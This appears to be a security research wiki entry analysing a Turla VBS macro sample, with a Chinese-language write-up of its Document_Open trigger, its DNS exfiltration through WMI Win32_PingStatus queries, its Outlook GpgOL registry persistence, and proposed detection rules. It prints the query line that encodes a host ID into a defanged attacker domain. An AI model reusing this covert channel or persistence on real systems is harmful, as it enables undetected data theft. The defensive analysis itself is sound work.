---
title: "俄 FSB Turla APT 宏脚本 macro_modified.vbs（首例 WMI Win32_PingStatus 隐蔽 DNS 隧道外传实样）"
type: sample_analysis
track: APT攻击
platform: Windows
family: "Turla (Secret Blizzard)"
sha256: d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8
first_seen: "2024-05-17"
source_pool: live_malwarebazaar
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] Turla Secret Blizzard ApolloShadow 运营商中间人劫持安装伪造根证书.md"
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\d2fad779289732d1\\d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8.vbs"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8.zip"
attack_surface: ["VBA-Document_Open-implant", "WMI-DNS-covert-channel"]
coercion_mechanisms: ["office-document-open-macro-trigger"]
evasion_techniques: ["wmi-pingstatus-dns-tunnel", "zero-http-c2-traffic"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] Turla Secret Blizzard ApolloShadow 运营商中间人劫持安装伪造根证书.md"
deception_subtype: apt_spearphish_chain
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# 俄 FSB Turla APT 宏脚本 macro_modified.vbs（首例 WMI Win32_PingStatus 隐蔽 DNS 隧道外传实样）

> **实测定位**：Wave 41 真实在野/权威归档样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8` |
| **原始交付文件名 / 归档** | `macro_modified.vbs` |
| **归属家族 / 赛道** | `Turla (Secret Blizzard)` / **APT攻击**（`Windows`） |
| **首次捕获 / 归档日期** | `2024-05-17`（来源：`live_malwarebazaar`） |
| **实测样本大小** | `5,513` 字节 |
| **本地落盘路径（永久留存）** | [d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8.vbs](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/d2fad779289732d1/d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8.vbs) |
| **本地归档路径** | [d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8.zip) |
| **父级事件档案** | [[[APT] Turla Secret Blizzard ApolloShadow 运营商中间人劫持安装伪造根证书]] |

## 2. 核心发现摘要

俄罗斯 **`Turla`** 极具技术深度的 5.5 KB VBA/VBS 隐蔽信道实样 `macro_modified.vbs`（`d2fad779`，带 `Option VBASupport 1` 同时兼容 Microsoft Office 与 LibreOffice 宏环境）。最震撼的发现位于脚本尾部：样本完全不发起容易被企业代理审计的 HTTP/HTTPS 请求，而是通过 WMI 查询 **`CreateObject("winmgmts://./root/cimv2").ExecQuery("Select * From Win32_PingStatus Where Address = '" & ID & "in[.]thedarktower[.]av[.]master[.]dns-cloud[.]net'")`**，借系统底层 ICMP/DNS 解析把目标主机标识 `ID` 编码进子域名穿透严格隔离的内网防火墙！

## 3. 逆向与静态结构实证

- WMI `Win32_PingStatus` 隐蔽 DNS 隧道铁证：利用 WMI 触发操作系统本机 DNS 递归查询将 `<ID>` 外传至权威域 `in[.]thedarktower[.]av[.]master[.]dns-cloud[.]net`，完全绕过 HTTP 出口代理与浏览器流量审计。
- 跨办公套件兼容声明：`Option VBASupport 1` + `Sub Document_Open()` 使同一段宏同时覆盖微软 Word 与欧洲政府机构广泛使用的开源 LibreOffice Writer。

## 4. 完整诱导与攻击链还原

诱使政府/科研人员在 Word 或 LibreOffice 中启用文档宏 -> `Document_Open` 采集主机身份 `ID` -> 通过 WMI `Win32_PingStatus` 向 `thedarktower[.]av[.]master[.]dns-cloud[.]net` 发起隐蔽 DNS 敲门与数据外传。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `HSDR`, `3B-Agent`
- **攻击面标签**：`Windows-VBA-DocumentOpen-Implant`, `Windows-WMI-DNS-CovertChannel`
- **诱导心理机制**：`office-document-open-macro-trigger`
- **对抗逃逸特征**：`wmi-win32-pingstatus-dns-exfiltration`, `zero-http-proxy-bypass`, `vba-support-option-dual-compat`
- **分层落地判定**：`SG` 将文档宏/VBS 中出现 `Win32_PingStatus` + 字符串拼接动态 DNS 域（如 `dns-cloud.net`）设立零误报 APT 隐蔽信道规则；`HSDR` 拦截办公软件进程通过 WMI `Win32_PingStatus` 向外部动态 DNS 发起高频子域解析；`3B-Agent` 识别 DNS 隧道外传。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`apt_spearphish_chain`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 纯文本 VBS 全字节可读，含 WMI Win32_PingStatus DNS 隧道查询、Gpg4win 注册表 LoadBehavior 写入等明确恶意行为串与硬编码隧道域名，静态特征层可命中，含 SG。
- **落盘二进制精确校验**：`SHA-256 = d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d2fad779289732d1/d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8.vbs)

**实证复核摘要**：样本为 5513 字节纯文本 VBA 文档模块 VBS，字节级 SHA-256 与 MD 记录一致（d2fad779…55e8），无任何 UI 密码框；其手法为宏自动执行后经 WMI Win32_PingStatus 走 DNS 隧道回连并篡改 Outlook GpgOL 插件注册表。静态边界：全字节可读但未实际运行，隧道可用性与域名解析状态未验证。

**本地磁盘实测证据锚点**：
- VBS 在 Document_Open() 中创建 winmgmts://./root/cimv2 对象并执行 Win32_PingStatus 查询，将计算机名逐字符三位十进制编码后拼入 `thedarktower[.]av[.]master[.]dns-cloud[.]net` 子域，实现仅依赖 ICMP 的 DNS 隧道外传
- 脚本检查 Gpg4winFolder 下 gpgol.dll 与 tempkeys.dat，并向 HKCU\SOFTWARE\Microsoft\Office\Outlook\Addins\GNU.GpgOL\LoadBehavior 写 REG_DWORD，滥用 Outlook GPG 插件作为持久化/收信通道

**自查纠偏记录（较旧版报告修正项）**：
- ground_truth urls 为空数组，而正文含硬编码域名 thedarktower[.]av[.]master[.]dns-cloud[.]net，IOC 提取口径未收录非 URL 域名
<!-- CLAUDE_AUDIT_END -->
